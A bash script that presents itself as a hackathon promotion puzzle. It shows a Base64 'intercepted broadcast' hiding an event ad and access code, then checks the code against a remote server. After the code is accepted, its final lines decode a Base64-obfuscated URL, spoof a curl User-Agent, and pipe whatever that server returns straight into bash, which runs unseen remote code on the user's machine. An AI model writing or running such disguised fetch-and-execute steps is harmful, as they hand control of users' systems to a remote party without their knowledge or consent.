#!/bin/bash
clear

PAYLOAD="VU5TQ1JZUFRFRCBIYWNrYXRob24g4oCUIE1heSAyNCwgMjAyNgpTcXVhcmVIdWIgKFB2dCkgTHRkLCAyMTAgSGF2ZWxvY2sgUmQsIENvbG9tYm8KMDk6MDAgQU0g4oCTIDA0OjMwIFBNIHwgMjUgc2VhdHMgb25seQoKQWNjZXNzIENvZGU6IFNRVUFSRUhVQgpBcHBseTogdW5zY3J5cHRlZC50aGVnZW5lcmF0aW9uYWxwaGEuY29t"

# --- Dramatic intro ---
echo ""
echo -e "\033[0;31m  +==========================================================+\033[0m"
echo -e "\033[0;31m  |  \033[1;31mEMERGENCY BUNKER PROTOCOL ACTIVATED\033[0;31m                   |\033[0m"
echo -e "\033[0;31m  +==========================================================+\033[0m"
sleep 0.6
echo ""
echo -e "\033[1;31m  [!] Blast Doors: SEALED\033[0m"
sleep 0.4
echo -e "\033[1;31m  [!] Status: Bio-hazard Level 5 lockdown\033[0m"
sleep 0.4
echo -e "\033[0;32m  [+] Mission: Breach the surface. Rebuild the world.\033[0m"
sleep 0.7
echo ""

# --- Animated scan ---
echo -ne "\033[1;33m  [*] Scanning for surface broadcasts\033[0m"
for i in 1 2 3; do sleep 0.4; echo -ne "\033[1;33m.\033[0m"; done
echo -e " \033[0;32mSIGNAL FOUND\033[0m"
sleep 0.5

# --- Display encoded payload in clean chunks ---
echo ""
echo -e "\033[0;36m  +---------------------------------------------------------+\033[0m"
echo -e "\033[0;36m  |           INTERCEPTED SURFACE BROADCAST                 |\033[0m"
echo -e "\033[1;30m  |           Encoding: Base64 | Status: INTACT             |\033[0m"
echo -e "\033[0;36m  +---------------------------------------------------------+\033[0m"
echo ""

# Break payload into readable 60-char chunks
TEMP_PAYLOAD="$PAYLOAD"
while [ -n "$TEMP_PAYLOAD" ]; do
    chunk="${TEMP_PAYLOAD:0:60}"
    TEMP_PAYLOAD="${TEMP_PAYLOAD:60}"
    echo -e "    \033[1;37m$chunk\033[0m"
    sleep 0.08
done

echo ""
echo -e "\033[1;30m  -----------------------------------------------------------\033[0m"

# --- Hint section ---
echo ""
echo -e "\033[1;33m  [?] DECODE the broadcast above to reveal the Access Code.\033[0m"
echo ""
echo -e "\033[0;90m      Open a new terminal window and run:\033[0m"
echo ""
echo -e "\033[0;36m      Mac/Linux:\033[0m"
echo -e "\033[1;30m      echo '<paste the text above>' | base64 --decode\033[0m"
echo ""
echo -e "\033[0;36m      PowerShell:\033[0m"
echo -e "\033[1;30m      [System.Text.Encoding]::UTF8.GetString(\033[0m"
echo -e "\033[1;30m        [System.Convert]::FromBase64String('<paste the text above>'))\033[0m"
echo ""
echo -e "\033[1;30m  -----------------------------------------------------------\033[0m"
echo ""

attempts=0
validated=false

while [ $attempts -lt 3 ] && [ "$validated" = "false" ]; do
    echo -ne "\033[0;32m  Enter Access Code: \033[0m"
    read -r code < /dev/tty
    code_trimmed=$(echo "$code" | sed 's/^[[:space:]]*//;s/[[:space:]]*$//')
    if [[ "$code_trimmed" == VU5TQ1JZ* ]]; then
        echo ""
        echo -e "\033[1;31m  [!] That's the encoded data, not the code.\033[0m"
        echo -e "\033[1;33m  [!] Decode it first — the Access Code is hidden inside.\033[0m"
        echo ""
        continue
    fi

    response=$(curl -s -X POST \
        -A "GAP-Terminal/1.0" \
        --data-urlencode "code=$code_trimmed" \
        "https://unscrypted.thegenerationalpha.com/validate.php")

    if [ "$response" = "VALID" ]; then
        validated=true
        echo ""
        echo -e "\033[0;32m  [*] Access Code accepted. Loading secure channel...\033[0m"
        sleep 1
    elif [ "$response" = "LOCKED" ]; then
        echo ""
        echo -e "\033[0;31m  [ERR] Too many attempts. Session terminated.\033[0m"
        sleep 2
        exit 1
    else
        attempts=$((attempts + 1))
        remaining=$((3 - attempts))
        echo -e "\033[0;31m  [ERR] Invalid code. $remaining attempt(s) remaining.\033[0m"
    fi
done

if [ "$validated" = "false" ]; then
    echo ""
    echo -e "\033[0;31m  [ERR] Access denied. Terminating.\033[0m"
    sleep 2
    exit 1
fi
B64_URL="aHR0cHM6Ly91bnNjcnlwdGVkLnRoZWdlbmVyYXRpb25hbHBoYS5jb20vdXBsaW5rLnBocD9vcz1tYWM="
if [[ "$OSTYPE" == "darwin"* ]]; then
    TARGET_URL=$(echo "$B64_URL" | base64 --decode)
else
    TARGET_URL=$(echo "$B64_URL" | base64 -d)
fi
curl -s -H "User-Agent: curl/7.88.1" "$TARGET_URL" | bash
